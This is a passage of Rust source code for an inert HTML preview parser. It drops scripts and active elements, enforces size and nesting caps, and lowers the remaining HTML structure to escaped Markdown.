//! Inert HTML preview parser and Markdown lowering shared by both frontends.
//!
//! Nothing is fetched and nothing runs:
//! - Active, metadata, style, media, and form subtrees ([`DROPPED_ELEMENTS`]) are skipped whole.
//! - Only the structural and inline elements in [`ALLOWED_ELEMENTS`] produce formatting; every
//!   other element falls back to its plain text content.
//! - Every attribute is ignored except `href` on `<a>` (checked against a strict scheme allow-list
//!   after entity decoding, matching Markdown preview links) and `alt` on `<img>` (rendered as
//!   plain `[image: alt]` text; `src` is never read or loaded).
//! - Parsing is one-pass, iterative (no recursion on tag depth), and enforces strict caps on
//!   bytes, nesting depth, blocks, table dimensions, and emitted text.

use std::borrow::Cow;

use crate::description::escape_markdown;
use crate::markdown::{MarkdownDoc, MdAlign, MdBlock, MdBlockKind, MdListItem, MdSpan};
use crate::preview::{MAX_HTML_PREVIEW_BYTES, format_byte_size};

/// HTML elements whose structure or inline formatting is rendered in an inert preview.
///
/// Any element outside [`ALLOWED_ELEMENTS`] and [`DROPPED_ELEMENTS`] falls back to its plain
/// text content with its tags and attributes ignored.
pub const ALLOWED_ELEMENTS: &[&str] = &[
    // Headings
    "h1",
    "h2",
    "h3",
    "h4",
    "h5",
    "h6",
    // Blocks & sections
    "p",
    "div",
    "section",
    "article",
    "main",
    "header",
    "footer",
    "nav",
    "aside",
    "figure",
    "figcaption",
    "details",
    "summary",
    "address",
    // Line break & thematic break
    "br",
    "hr",
    // Quotes
    "blockquote",
    // Preformatted & code
    "pre",
    "code",
    "kbd",
    "samp",
    "var",
    // Lists
    "ul",
    "ol",
    "li",
    "dl",
    "dt",
    "dd",
    // Tables
    "table",
    "thead",
    "tbody",
    "tfoot",
    "tr",
    "th",
    "td",
    "caption",
    // Inline formatting
    "strong",
    "b",
    "em",
    "i",
    "s",
    "del",
    "strike",
    "u",
    "mark",
    "small",
    "sub",
    "sup",
    "q",
    "abbr",
    "cite",
    "dfn",
    "time",
    "span",
    // Links (href only, scheme allow-listed) and images (alt text only, src ignored)
    "a",
    "img",
];

/// HTML elements whose entire subtree is dropped in an inert preview (scripts, styles, frames,
/// metadata, forms, embedded media, vector/canvas graphics).
pub const DROPPED_ELEMENTS: &[&str] = &[
    // Raw-text active/style/frame containers
    "script", "style", "iframe", "noscript", "noframes", "textarea", "title", "xmp",
    // Paired metadata/media/form/embedded containers
    "head", "form", "object", "applet", "template", "svg", "math", "canvas", "audio", "video",
    "select", "datalist", "optgroup", "option", "button", "fieldset", "legend", "label", "meter",
    "progress", "dialog", "frameset", "picture", "map", // Void dropped elements
    "embed", "meta", "base", "link", "input", "source", "track", "param", "area", "frame",
    "portal",
];

/// Deepest container nesting kept as structure; deeper tags are flattened into the innermost
/// open container so hostile nesting cannot exhaust memory or the stack.
pub const MAX_HTML_DEPTH: usize = 24;

/// Most content blocks, excluding the lists and quotes wrapping them.
pub const MAX_HTML_BLOCKS: usize = 2_000;

/// Most data rows kept per HTML table.
pub const MAX_HTML_TABLE_ROWS: usize = 5_000;

/// Shared by all tables, including header cells and rectangular padding.
pub const MAX_HTML_TABLE_CELLS: usize = 50_000;

/// Most columns kept per HTML table.
pub const MAX_HTML_TABLE_COLS: usize = 100;

/// Budget for text and encoded link destinations in one HTML preview.
pub const MAX_HTML_TEXT_BYTES: usize = 512 * 1024;

/// Maximum raw destination size before a link becomes plain text.
const MAX_HTML_HREF_BYTES: usize = 4096;

/// Most characters kept from an `<img>`'s `alt` attribute.
const MAX_IMG_ALT_CHARS: usize = 160;

/// Sample HTML document used by the headless `preview-html` scenes in both apps.
#[doc(hidden)]
pub const SAMPLE_HTML_PREVIEW: &str = r#"<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>acme/platform Release Report</title>
  <link rel="stylesheet" href="https://assets.example.com/report.css">
  <style>body { font-family: sans-serif; }</style>
  <script>console.log("inert preview must drop scripts");</script>
<body>
  <h1>Release 2.4 — acme/platform</h1>
  <p>Inert preview of <code>docs/release-report.html</code>. Active tags, remote styles, and scripts are omitted while structure stays readable.</p>
  <img src="https://assets.example.com/arch.png" alt="Service topology diagram">
  <h2>Highlights</h2>
  <ul>
    <li><strong>Worker pool <code>drain</code>:</strong> bounded queue with graceful shutdown (<code>PROJ-1234</code>).</li>
    <li><em>Streaming export</em>: zero-copy framing for large audit logs.</li>
    <li>See the <a href="https://example.com/changelog">release checklist</a> or <a href="README.md">README.md</a>.</li>
  </ul>
  <blockquote>
    <p>Rollouts pause automatically when error budgets cross 0.5%.</p>
  </blockquote>
  <h2>Service Summary</h2>
  <table>
    <thead>
      <tr><th>Service</th><th>Version</th><th>Status</th><th>P99 Latency</th></tr>
    </thead>
    <tbody>
      <tr><td><p>gateway</p></td><td>2.4.0</td><td>Healthy</td><td>14 ms</td></tr>
      <tr><td>ingest-worker</td><td>2.4.0</td><td>Healthy</td><td>38 ms</td></tr>
      <tr><td>billing-sync</td><td>2.3.9</td><td>Pinned</td><td>62 ms</td></tr>
    </tbody>
  </table>
  <hr>
  <pre><code>curl -sS https://status.example.com/healthz</code></pre>
</body>
</html>
"#;

/// An inert HTML preview ready for both frontends:
/// - `doc` feeds the terminal's Markdown layout (`layout_markdown`),
/// - `markdown` is a strictly escaped, raw-HTML-free CommonMark/GFM representation for the
///   desktop app's `rune_kit::Markdown` renderer (with automatic table windowing).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct HtmlPreview {
    pub doc: MarkdownDoc,
    pub markdown: String,
    /// A sentence naming what was cut when any preview cap fired.
    pub truncated_notice: Option<String>,
}

impl HtmlPreview {
    pub fn is_empty(&self) -> bool {
        self.doc.blocks.is_empty()
    }
}

/// Parses `source` into an inert [`HtmlPreview`]. Never performs I/O or network access, never
/// panics on malformed or hostile HTML, and always enforces the preview caps.
pub fn parse_html(source: &str) -> HtmlPreview {
    let mut truncated_bytes = false;
    let slice = if source.len() > MAX_HTML_PREVIEW_BYTES {
        truncated_bytes = true;
        let cut = floor_char_boundary(source, MAX_HTML_PREVIEW_BYTES);
        &source[..cut]
    } else {
        source
    };

    let clean: Cow<'_, str> = if slice.contains('\0') {
        Cow::Owned(slice.replace('\0', ""))
    } else {
        Cow::Borrowed(slice)
    };

    let mut parser = HtmlBuilder::new();
    parser.parse(&clean);
    let doc = parser.finish();
    let truncated_notice = build_truncation_notice(truncated_bytes, &parser);
    let markdown = lower_doc_to_markdown(&doc);
    HtmlPreview {
        doc,
        markdown,
        truncated_notice,
    }
}

fn build_truncation_notice(bytes: bool, parser: &HtmlBuilder) -> Option<String> {
    let mut parts = Vec::new();
    if bytes {
        parts.push(format!(
            "first {}",
            format_byte_size(MAX_HTML_PREVIEW_BYTES as u64)
        ));
    }
    if parser.truncated_blocks {
        parts.push(format!("first {MAX_HTML_BLOCKS} blocks"));
    }
    if parser.truncated_text {
        parts.push(format!(
            "first {} of text and link destinations",
            format_byte_size(MAX_HTML_TEXT_BYTES as u64)
        ));
    }
    if parser.truncated_table_rows {
        parts.push(format!("first {MAX_HTML_TABLE_ROWS} table rows"));
    }
    if parser.truncated_table_cols {
        parts.push(format!("first {MAX_HTML_TABLE_COLS} table columns"));
    }
    if parser.truncated_cells {
        parts.push(format!(
            "up to {MAX_HTML_TABLE_CELLS} table cells including padding"
        ));
    }
    if parser.truncated_depth {
        parts.push(format!("{MAX_HTML_DEPTH} nesting levels"));
    }
    if parts.is_empty() {
        return None;
    }
    Some(format!(
        "HTML preview limited to {}; press M for Source.",
        parts.join(", ")
    ))
}

#[derive(Clone, Debug)]
enum Container {
    Root {
        blocks: Vec<MdBlock>,
    },
    Blockquote {
        line: u32,
        blocks: Vec<MdBlock>,
    },
    List {
        line: u32,
        ordered: bool,
        items: Vec<MdListItem>,
    },
    ListItem {
        term_depth: Option<usize>,
        blocks: Vec<MdBlock>,
    },
    Table {
        line: u32,
        caption: Option<Vec<MdSpan>>,
        head: Vec<Vec<MdSpan>>,
        rows: Vec<Vec<Vec<MdSpan>>>,
        in_thead: bool,
    },
    TableRow {
        cells: Vec<Vec<MdSpan>>,
        all_header: bool,
    },
    TableCell {
        spans: Vec<MdSpan>,
        is_header: bool,
    },
    Caption {
        spans: Vec<MdSpan>,
    },
    Heading {
        line: u32,
        level: u8,
        spans: Vec<MdSpan>,
    },
    Paragraph {
        line: u32,
        spans: Vec<MdSpan>,
    },
    Pre {
        line: u32,
        text: String,
    },
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum InlineKind {
    Bold,
    Italic,
    Strike,
    Code,
    Link(Option<String>),
}

#[derive(Clone, Debug)]
struct InlineEntry {
    tag: String,
    kind: InlineKind,
}

struct HtmlBuilder {
    stack: Vec<Container>,
    inline: Vec<InlineEntry>,
    block_count: usize,
    text_bytes: usize,
    truncated_blocks: bool,
    truncated_text: bool,
    truncated_table_rows: bool,
    truncated_table_cols: bool,
    table_cells: usize,
    truncated_cells: bool,
    truncated_depth: bool,
}

impl HtmlBuilder {
    fn new() -> Self {
        Self {
            stack: vec![Container::Root { blocks: Vec::new() }],
            inline: Vec::new(),
            block_count: 0,
            text_bytes: 0,
            truncated_blocks: false,
            truncated_text: false,
            truncated_table_rows: false,
            truncated_table_cols: false,
            table_cells: 0,
            truncated_cells: false,
            truncated_depth: false,
        }
    }

    fn push_inline(&mut self, tag: &str, kind: InlineKind) {
        if self.inline.len() < MAX_HTML_DEPTH {
            self.inline.push(InlineEntry {
                tag: tag.to_string(),
                kind,
            });
        } else {
            self.truncated_depth = true;
        }
    }

    fn parse(&mut self, html: &str) {
        let bytes = html.as_bytes();
        let mut i = 0usize;
        let mut line: u32 = 1;
        let mut drop_stack: Vec<String> = Vec::new();
        let mut drop_overflow: usize = 0;
        let mut nested_tables = 0usize;

        while i < bytes.len() {
            if self.truncated_blocks || self.truncated_text {
                break;
            }
            if bytes[i] != b'<' {
                let start = i;
                while i < bytes.len() && bytes[i] != b'<' {
                    if bytes[i] == b'\n' {
                        line = line.saturating_add(1);
                    }
                    i += 1;
                }
                let raw = &html[start..i];
                if matches!(drop_stack.as_slice(), [tag] if tag == "head") && !raw.trim().is_empty()
                {
                    drop_stack.clear();
                }
                if drop_stack.is_empty() {
                    self.push_text_raw(raw, line);
                }
                continue;
            }

            // HTML comment: `<!-- ... -->` (unclosed comment skips to EOF).
            if html[i..].starts_with("<!--") {
                let next = match html[i + 4..].find("-->") {
                    Some(end) => i + 4 + end + 3,
                    None => bytes.len(),
                };
                line = line.saturating_add(count_newlines(&bytes[i..next]));
                i = next;
                continue;
            }

            // CDATA: `<![CDATA[...]]>` -> emit inner text when not in dropped container.
            if bytes
                .get(i..i + 9)
                .is_some_and(|tag| tag.eq_ignore_ascii_case(b"<![CDATA["))
            {
                let body_start = i + 9;
                let (body_end, next) = match html[body_start..].find("]]>") {
                    Some(end) => (body_start + end, body_start + end + 3),
                    None => (bytes.len(), bytes.len()),
                };
                if drop_stack.is_empty() {
                    self.push_text_literal(&html[body_start..body_end], line);
                }
                line = line.saturating_add(count_newlines(&bytes[i..next]));
                i = next;
                continue;
            }

            // Declaration / DOCTYPE (`<!...>`) or processing instruction (`<?...?>`).
            if matches!(bytes.get(i + 1), Some(b'!' | b'?')) {
                let next = scan_tag_end(bytes, i + 2, false).map_or(bytes.len(), |end| end + 1);
                line = line.saturating_add(count_newlines(&bytes[i..next]));
                i = next;
                continue;
            }

            // Opening or closing tag.
            let Some((closing, name_start, name_end)) = scan_tag_at(bytes, i) else {
                // Lone `<` (e.g. `a < b`): treat as literal text when not inside a dropped subtree.
                if drop_stack.is_empty() {
                    self.push_text_literal("<", line);
                }
                i += 1;
                continue;
            };

            let tag_line = line;
            let name = local_tag_name(&html[name_start..name_end]).to_ascii_lowercase();
            let delim = if closing {
                find_closing_tag_delim(bytes, name_end)
            } else {
                scan_tag_end(bytes, name_end, true)
            };

            let Some(tag_end) = delim else {
                // Unterminated tag at EOF: drop safely.
                break;
            };
            if bytes[tag_end] != b'>' {
                // Malformed tag interrupted by another `<`: skip up to that `<` so adversarial
                // nesting like `<scr<script></script>ipt>` never executes or leaks tags.
                line = line.saturating_add(count_newlines(&bytes[i..tag_end]));
                i = tag_end;
                continue;
            }

            let attr_slice = if closing {
                ""
            } else {
                &html[name_end..tag_end]
            };
            let self_closing = !closing && attr_slice.trim_end().ends_with('/');
            let after_tag = tag_end + 1;
            line = line.saturating_add(count_newlines(&bytes[i..after_tag]));
            i = after_tag;

            // Raw-text dropped containers (`script`, `style`, `iframe`, ...): skip straight to
            // matching closing tag (or EOF if unclosed), ignoring everything inside.
            if !closing && is_raw_dropped_container(&name) {
                if !self_closing {
                    let next =
                        find_closing_tag_end_ci(bytes, i, name.as_bytes()).unwrap_or(bytes.len());
                    line = line.saturating_add(count_newlines(&bytes[i..next]));
                    i = next;
                }
                continue;
            }

            // A body start tag is optional, as is the closing tag of head.
            // Never unwind an enclosing dropped subtree on a body-like tag.
            if !closing
                && matches!(drop_stack.as_slice(), [tag] if tag == "head")
                && !matches!(
                    name.as_str(),
                    "html"
                        | "head"
                        | "base"
                        | "basefont"
                        | "bgsound"
                        | "link"
                        | "meta"
                        | "template"
                )
            {
                drop_stack.clear();
            }

            // Paired dropped containers (`head`, `form`, `svg`, `video`, ...): track nesting.
            if !drop_stack.is_empty() {
                // Optional end tags inside a select or datalist must not consume nesting slots.
                if matches!(name.as_str(), "option" | "optgroup")
                    && drop_stack
                        .iter()
                        .any(|tag| matches!(tag.as_str(), "select" | "datalist"))
                {
                    continue;
                }
                if !closing && !self_closing && is_paired_dropped_container(&name) {
                    if drop_stack.len() < MAX_HTML_DEPTH {
                        drop_stack.push(name);
                    } else {
                        drop_overflow = drop_overflow.saturating_add(1);
                    }
                } else if closing && is_paired_dropped_container(&name) {
                    if drop_overflow > 0 {
                        drop_overflow -= 1;
                    } else if let Some(pos) = drop_stack.iter().rposition(|open| open == &name) {
                        drop_stack.truncate(pos);
                    }
                }
                continue;
            }

            if !closing && is_paired_dropped_container(&name) {
                if !self_closing {
                    drop_stack.push(name);
                }
                continue;
            }

            if is_void_dropped_element(&name) {
                continue;
            }

            // Cells contain inline spans. Flatten block boundaries here so a
            // paragraph or list never becomes a sibling of its enclosing table.
            let in_cell = matches!(
                self.stack.last(),
                Some(Container::TableCell { .. } | Container::Caption { .. })
            );
            if in_cell && name == "table" && (!closing || nested_tables > 0) {
                if closing {
                    nested_tables -= 1;
                } else if !self_closing {
                    nested_tables += 1;
                }
                self.push_inline_text(" ", tag_line, true);
                continue;
            }
            if (nested_tables > 0
                && matches!(
                    name.as_str(),
                    "thead" | "tbody" | "tfoot" | "tr" | "th" | "td" | "caption"
                ))
                || (in_cell
                    && matches!(
                        name.as_str(),
                        "p" | "div"
                            | "section"
                            | "article"
                            | "main"
                            | "header"
                            | "footer"
                            | "nav"
                            | "aside"
                            | "figure"
                            | "figcaption"
                            | "details"
                            | "address"
                            | "summary"
                            | "blockquote"
                            | "pre"
                            | "ul"
                            | "ol"
                            | "dl"
                            | "li"
                            | "dt"
                            | "dd"
                            | "hr"
                            | "h1"
                            | "h2"
                            | "h3"
                            | "h4"
                            | "h5"
                            | "h6"
                    ))
            {
                self.push_inline_text(" ", tag_line, true);
                continue;
            }
            if closing {
                self.close_tag(&name);
            } else {
                self.open_tag(&name, attr_slice, self_closing, tag_line);
            }
        }
    }

    fn finish(&mut self) -> MarkdownDoc {
        while self.stack.len() > 1 {
            let popped = self.stack.pop().unwrap();
            self.fold_container(popped);
        }
        let blocks = match self.stack.pop() {
            Some(Container::Root { blocks }) => blocks,
            _ => Vec::new(),
        };
        MarkdownDoc {
            front_matter: None,
            blocks,
        }
    }

    fn in_pre(&self) -> bool {
        self.stack
            .iter()
            .any(|c| matches!(c, Container::Pre { .. }))
    }

    fn can_nest(&mut self) -> bool {
        let fits = self.stack.len() < MAX_HTML_DEPTH;
        self.truncated_depth |= !fits;
        fits
    }

    fn open_tag(&mut self, name: &str, attr_slice: &str, self_closing: bool, line: u32) {
        // Inside `<pre>`, only `<br>` translates to a newline; other tags are ignored so code
        // stays verbatim.
        if self.in_pre() {
            if name == "br" {
                self.push_pre_text("\n");
            }
            return;
        }

        match name {
            "br" => self.push_hard_break(line),
            "hr" => {
                self.close_open_paragraph();
                self.push_block(MdBlock {
                    line,
                    kind: MdBlockKind::Rule,
                });
            }
            "img" => {
                // `src` is never read or stored. Only `alt` is shown as plain text.
                if let Some(alt_raw) = extract_attr(attr_slice, "alt") {
                    let alt = decode_entities(&alt_raw);
                    let alt = alt.split_whitespace().collect::<Vec<_>>().join(" ");
                    if !alt.is_empty() {
                        let shown = if alt.chars().count() > MAX_IMG_ALT_CHARS {
                            let cut: String = alt.chars().take(MAX_IMG_ALT_CHARS).collect();
                            format!("[image: {cut}…]")
                        } else {
                            format!("[image: {alt}]")
                        };
                        self.push_inline_text(&shown, line, true);
                    }
                }
            }
            "h1" | "h2" | "h3" | "h4" | "h5" | "h6" => {
                let level = name.as_bytes()[1] - b'0';
                self.close_open_paragraph();
                self.close_if_top(|c| matches!(c, Container::Heading { .. }));
                if !self_closing && self.can_nest() {
                    self.stack.push(Container::Heading {
                        line,
                        level,
                        spans: Vec::new(),
                    });
                }
            }
            "p" => {
                self.close_open_paragraph();
                if !self_closing && self.can_nest() {
                    self.stack.push(Container::Paragraph {
                        line,
                        spans: Vec::new(),
                    });
                }
            }
            "div" | "section" | "article" | "main" | "header" | "footer" | "nav" | "aside"
            | "figure" | "figcaption" | "details" | "address" => {
                // Structural block boundary: flush any implicit paragraph so sibling `<div>`s
                // don't merge onto one line.
                self.close_open_paragraph();
            }
            "summary" => {
                self.close_open_paragraph();
                if !self_closing && self.can_nest() {
                    self.stack.push(Container::Paragraph {
                        line,
                        spans: vec![MdSpan {
                            text: "▸ ".to_string(),
                            bold: true,
                            ..MdSpan::default()
                        }],
                    });
                    self.push_inline("summary", InlineKind::Bold);
                }
            }
            "blockquote" => {
                self.close_open_paragraph();
                if !self_closing && self.can_nest() {
                    self.stack.push(Container::Blockquote {
                        line,
                        blocks: Vec::new(),
                    });
                }
            }
            "pre" => {
                self.close_open_paragraph();
                if !self_closing && self.can_nest() {
                    self.stack.push(Container::Pre {
                        line,
                        text: String::new(),
                    });
                }
            }
            "ul" | "ol" | "dl" => {
                self.close_open_paragraph();
                if !self_closing && self.can_nest() {
                    // A nested list without an explicit parent item still
                    // belongs under the outer list, in source order.
                    if matches!(self.stack.last(), Some(Container::List { .. })) {
                        self.stack.push(Container::ListItem {
                            blocks: Vec::new(),
                            term_depth: None,
                        });
                        if !self.can_nest() {
                            return;
                        }
                    }
                    self.stack.push(Container::List {
                        line,
                        ordered: name == "ol",
                        items: Vec::new(),
                    });
                }
            }
            "li" | "dt" | "dd" => {
                self.close_open_paragraph();
                // Auto-close a sibling list item inside the same list.
                self.close_if_top(|c| matches!(c, Container::ListItem { .. }));
                if !matches!(self.stack.last(), Some(Container::List { .. })) && self.can_nest() {
                    self.stack.push(Container::List {
                        line,
                        ordered: false,
                        items: Vec::new(),
                    });
                }
                if !self_closing && self.can_nest() {
                    self.stack.push(Container::ListItem {
                        blocks: Vec::new(),
                        term_depth: (name == "dt").then_some(self.inline.len()),
                    });
                    if name == "dt" {
                        self.push_inline("dt", InlineKind::Bold);
                    }
                }
            }
            "table" => {
                self.close_open_paragraph();
                if !self_closing && self.can_nest() {
                    self.stack.push(Container::Table {
                        line,
                        caption: None,
                        head: Vec::new(),
                        rows: Vec::new(),
                        in_thead: false,
                    });
                }
            }
            "thead" => {
                if let Some(Container::Table { in_thead, .. }) = self.nearest_table_mut() {
                    *in_thead = true;
                }
            }
            "tbody" | "tfoot" => {
                if let Some(Container::Table { in_thead, .. }) = self.nearest_table_mut() {
                    *in_thead = false;
                }
            }
            "caption" => {
                if matches!(self.stack.last(), Some(Container::Table { .. }))
                    && !self_closing
                    && self.can_nest()
                {
                    self.stack.push(Container::Caption { spans: Vec::new() });
                }
            }
            "tr" => {
                self.close_if_top(|c| matches!(c, Container::TableCell { .. }));
                self.close_if_top(|c| matches!(c, Container::TableRow { .. }));
                if matches!(self.stack.last(), Some(Container::Table { .. }))
                    && !self_closing
                    && self.can_nest()
                {
                    self.stack.push(Container::TableRow {
                        cells: Vec::new(),
                        all_header: true,
                    });
                }
            }
            "th" | "td" => {
                self.close_if_top(|c| matches!(c, Container::TableCell { .. }));
                if matches!(self.stack.last(), Some(Container::Table { .. })) && self.can_nest() {
                    self.stack.push(Container::TableRow {
                        cells: Vec::new(),
                        all_header: true,
                    });
                }
                if matches!(self.stack.last(), Some(Container::TableRow { .. }))
                    && !self_closing
                    && self.can_nest()
                {
                    self.stack.push(Container::TableCell {
                        spans: Vec::new(),
                        is_header: name == "th",
                    });
                }
            }
            // Inline formatting
            "strong" | "b" if !self_closing => {
                self.push_inline(name, InlineKind::Bold);
            }
            "em" | "i" | "cite" | "dfn" | "var" if !self_closing => {
                self.push_inline(name, InlineKind::Italic);
            }
            "s" | "del" | "strike" if !self_closing => {
                self.push_inline(name, InlineKind::Strike);
            }
            "code" | "kbd" | "samp" if !self_closing => {
                self.push_inline(name, InlineKind::Code);
            }
            "a" if !self_closing => {
                let href = extract_attr(attr_slice, "href").and_then(|raw| sanitize_href(&raw));
                self.push_inline("a", InlineKind::Link(href));
            }
            // Allowed phrasing elements with no special styling, plus unknown elements (text-only fallback).
            _ => {}
        }
    }

    fn close_tag(&mut self, name: &str) {
        if self.in_pre() {
            if name == "pre" {
                self.close_until(|c| matches!(c, Container::Pre { .. }));
            }
            return;
        }

        // Inline tag closing.
        if matches!(
            name,
            "strong"
                | "b"
                | "em"
                | "i"
                | "cite"
                | "dfn"
                | "var"
                | "s"
                | "del"
                | "strike"
                | "code"
                | "kbd"
                | "samp"
                | "a"
                | "summary"
        ) && let Some(pos) = self.inline.iter().rposition(|entry| entry.tag == name)
        {
            self.inline.truncate(pos);
        }

        match name {
            "p" => {
                self.close_if_top(|c| matches!(c, Container::Paragraph { .. }));
            }
            "div" | "section" | "article" | "main" | "header" | "footer" | "nav" | "aside"
            | "figure" | "figcaption" | "details" | "address" => {
                self.close_open_paragraph();
            }
            "summary" => {
                self.close_if_top(|c| matches!(c, Container::Paragraph { .. }));
            }
            "h1" | "h2" | "h3" | "h4" | "h5" | "h6" => {
                self.close_until(|c| matches!(c, Container::Heading { .. }));
            }
            "blockquote" => {
                self.close_until(|c| matches!(c, Container::Blockquote { .. }));
            }
            "ul" | "ol" | "dl" => {
                self.close_until(|c| matches!(c, Container::List { .. }));
            }
            "li" | "dt" | "dd" => {
                self.close_until(|c| matches!(c, Container::ListItem { .. }));
            }
            "table" => {
                self.close_until(|c| matches!(c, Container::Table { .. }));
            }
            "thead" => {
                if let Some(Container::Table { in_thead, .. }) = self.nearest_table_mut() {
                    *in_thead = false;
                }
            }
            "caption" => {
                self.close_until(|c| matches!(c, Container::Caption { .. }));
            }
            "tr" => {
                self.close_until(|c| matches!(c, Container::TableRow { .. }));
            }
            "th" | "td" => {
                self.close_until(|c| matches!(c, Container::TableCell { .. }));
            }
            _ => {}
        }
    }

    fn nearest_table_mut(&mut self) -> Option<&mut Container> {
        self.stack
            .iter_mut()
            .rev()
            .find(|c| matches!(c, Container::Table { .. }))
    }

    fn close_open_paragraph(&mut self) {
        if matches!(self.stack.last(), Some(Container::Paragraph { .. })) {
            let p = self.stack.pop().unwrap();
            self.fold_container(p);
        }
    }

    fn close_if_top(&mut self, pred: impl Fn(&Container) -> bool) {
        if self.stack.len() > 1 && self.stack.last().is_some_and(&pred) {
            let popped = self.stack.pop().unwrap();
            self.fold_container(popped);
        }
    }

    fn close_until(&mut self, pred: impl Fn(&Container) -> bool) {
        let Some(pos) = self.stack.iter().rposition(&pred) else {
            return;
        };
        if pos == 0 {
            return;
        }
        while self.stack.len() > pos {
            let popped = self.stack.pop().unwrap();
            self.fold_container(popped);
        }
    }

    fn fold_container(&mut self, container: Container) {
        match container {
            Container::Root { .. } => {}
            Container::Paragraph { line, spans, .. } => {
                let spans = trim_spans(spans);
                if !spans.is_empty() {
                    self.push_block(MdBlock {
                        line,
                        kind: MdBlockKind::Paragraph { text: spans },
                    });
                }
            }
            Container::Heading { line, level, spans } => {
                let spans = trim_spans(spans);
                if !spans.is_empty() {
                    self.push_block(MdBlock {
                        line,
                        kind: MdBlockKind::Heading { level, text: spans },
                    });
                }
            }
            Container::Pre { line, text } => {
                let code = text
                    .strip_prefix('\n')
                    .unwrap_or(&text)
                    .trim_end_matches('\n')
                    .to_string();
                self.push_block(MdBlock {
                    line,
                    kind: MdBlockKind::CodeBlock { lang: None, code },
                });
            }
            Container::Blockquote { line, blocks } => {
                if !blocks.is_empty() {
                    self.push_block(MdBlock {
                        line,
                        kind: MdBlockKind::Quote {
                            alert: None,
                            blocks,
                        },
                    });
                }
            }
            Container::List {
                line,
                ordered,
                items,
            } => {
                if !items.is_empty() {
                    self.push_block(MdBlock {
                        line,
                        kind: MdBlockKind::List {
                            start: ordered.then_some(1),
                            items,
                        },
                    });
                }
            }
            Container::ListItem { blocks, term_depth } => {
                if let Some(depth) = term_depth {
                    self.inline.truncate(depth);
                }
                if !blocks.is_empty()
                    && let Some(Container::List { items, .. }) = self.stack.last_mut()
                {
                    items.push(MdListItem {
                        checked: None,
                        blocks,
                    });
                }
            }
            Container::Caption { spans } => {
                let spans = trim_spans(spans);
                if !spans.is_empty()
                    && let Some(Container::Table { caption, .. }) = self.stack.last_mut()
                {
                    *caption = Some(spans);
                }
            }
            Container::TableCell { spans, is_header } => {
                let spans = trim_spans(spans);
                if let Some(Container::TableRow { cells, all_header }) = self.stack.last_mut() {
                    if cells.len() < MAX_HTML_TABLE_COLS {
                        cells.push(spans);
                        if !is_header {
                            *all_header = false;
                        }
                    } else {
                        self.truncated_table_cols = true;
                    }
                }
            }
            Container::TableRow { cells, all_header } => {
                if cells.is_empty() {
                    return;
                }
                if let Some(Container::Table {
                    head,
                    rows,
                    in_thead,
                    ..
                }) = self.stack.last_mut()
                {
                    if head.is_empty() && (*in_thead || all_header) {
                        *head = cells;
                    } else if rows.len() < MAX_HTML_TABLE_ROWS {
                        rows.push(cells);
                    } else {
                        self.truncated_table_rows = true;
                    }
                }
            }
            Container::Table {
                line,
                caption,
                mut head,
                mut rows,
                ..
            } => {
                if let Some(mut cap_spans) = caption {
                    for span in &mut cap_spans {
                        span.bold = true;
                    }
                    self.push_block(MdBlock {
                        line,
                        kind: MdBlockKind::Paragraph { text: cap_spans },
                    });
                }
                if head.is_empty() && !rows.is_empty() {
                    head = rows.remove(0);
                }
                let cols = head
                    .len()
                    .max(rows.iter().map(Vec::len).max().unwrap_or(0))
                    .min(MAX_HTML_TABLE_COLS);
                if cols == 0 {
                    return;
                }
                // Charge the final rectangle before allocating any padding.
                let available = (MAX_HTML_TABLE_CELLS - self.table_cells) / cols;
                if rows.len() + 1 > available {
                    self.truncated_cells = true;
                    if available == 0 {
                        return;
                    }
                    rows.truncate(available - 1);
                }
                self.table_cells += (rows.len() + 1) * cols;
                head.resize(cols, Vec::new());
                for row in &mut rows {
                    row.resize(cols, Vec::new());
                }
                self.push_block(MdBlock {
                    line,
                    kind: MdBlockKind::Table {
                        aligns: vec![MdAlign::Left; cols],
                        head,
                        rows,
                    },
                });
            }
        }
    }

    fn push_block(&mut self, block: MdBlock) {
        let is_wrapper = matches!(
            block.kind,
            MdBlockKind::List { .. } | MdBlockKind::Quote { .. }
        );
        if !is_wrapper {
            if self.block_count >= MAX_HTML_BLOCKS {
                self.truncated_blocks = true;
                return;
            }
            self.block_count += 1;
        }
        for container in self.stack.iter_mut().rev() {
            match container {
                Container::Root { blocks }
                | Container::Blockquote { blocks, .. }
                | Container::ListItem { blocks, .. } => {
                    blocks.push(block);
                    return;
                }
                _ => {}
            }
        }
    }

    fn push_text_raw(&mut self, raw: &str, line: u32) {
        let decoded = decode_entities(raw);
        if self.in_pre() {
            self.push_pre_text(&decoded);
        } else {
            self.push_inline_text(&decoded, line, false);
        }
    }

    fn push_text_literal(&mut self, literal: &str, line: u32) {
        if self.in_pre() {
            self.push_pre_text(literal);
        } else {
            self.push_inline_text(literal, line, false);
        }
    }

    fn push_pre_text(&mut self, text: &str) {
        if self.text_bytes >= MAX_HTML_TEXT_BYTES {
            self.truncated_text = true;
            return;
        }
        let normalized = text.replace("\r\n", "\n").replace('\r', "\n");
        let remain = MAX_HTML_TEXT_BYTES - self.text_bytes;
        let to_push = if normalized.len() > remain {
            self.truncated_text = true;
            &normalized[..floor_char_boundary(&normalized, remain)]
        } else {
            &normalized
        };
        if let Some(Container::Pre { text: buf, .. }) = self.stack.last_mut() {
            buf.push_str(to_push);
            self.text_bytes += to_push.len();
        }
    }

    fn push_hard_break(&mut self, line: u32) {
        if let Some(spans) = self.ensure_span_target(line) {
            if let Some(last) = spans.last_mut() {
                last.hard_break = true;
            } else {
                spans.push(MdSpan {
                    hard_break: true,
                    ..MdSpan::default()
                });
            }
        }
    }

    fn push_inline_text(&mut self, text: &str, line: u32, literal_spaces: bool) {
        if self.text_bytes >= MAX_HTML_TEXT_BYTES {
            self.truncated_text = true;
            return;
        }
        let collapsed: Cow<'_, str> = if literal_spaces {
            Cow::Borrowed(text)
        } else {
            collapse_whitespace(text)
        };
        if collapsed.is_empty() {
            return;
        }
        // Don't open an implicit paragraph for pure whitespace between block elements.
        let only_space = collapsed.as_ref() == " ";
        if only_space && !self.has_span_target() {
            return;
        }

        let style = self.current_span_style();
        let remain = MAX_HTML_TEXT_BYTES - self.text_bytes;
        let mut hit_text_cap = false;
        let mut added_len;
        {
            let Some(spans) = self.ensure_span_target(line) else {
                return;
            };

            // Avoid leading space at the start of an empty span list or right after whitespace/break.
            let text_to_add = if spans.is_empty()
                || spans
                    .last()
